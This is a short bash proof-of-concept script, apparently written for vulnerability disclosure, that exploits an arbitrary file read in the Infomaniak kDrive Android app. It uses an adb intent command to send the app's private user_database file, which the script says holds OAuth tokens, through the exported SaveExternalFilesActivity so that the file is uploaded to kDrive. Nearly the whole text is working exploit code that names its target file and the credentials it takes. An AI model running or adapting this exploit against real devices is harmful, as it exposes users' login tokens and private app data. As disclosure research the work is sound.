#!/bin/bash

# POC for Arbitrary File Read in Infomaniak kDrive Android app

# Target Activity: com.infomaniak.drive/.ui.SaveExternalFilesActivity
# Sensitive File: /data/data/com.infomaniak.drive/databases/user_database

echo "[*] Triggering Internal Data Leak via SaveExternalFilesActivity..."

adb shell am start \
    -n com.infomaniak.drive/com.infomaniak.drive.ui.SaveExternalFilesActivity \
    -a android.intent.action.SEND \
    --eu android.intent.extra.STREAM "file:///data/data/com.infomaniak.drive/databases/user_database" \
    -t "*/*"

echo ""
echo "[!] If kDrive is installed and logged in, it will now display the 'Save to kDrive' screen."
echo "[!] The file to be saved will be 'user_database', which contains sensitive OAuth tokens."
echo "[!] Once the user clicks 'Save', the database will be uploaded to kDrive."
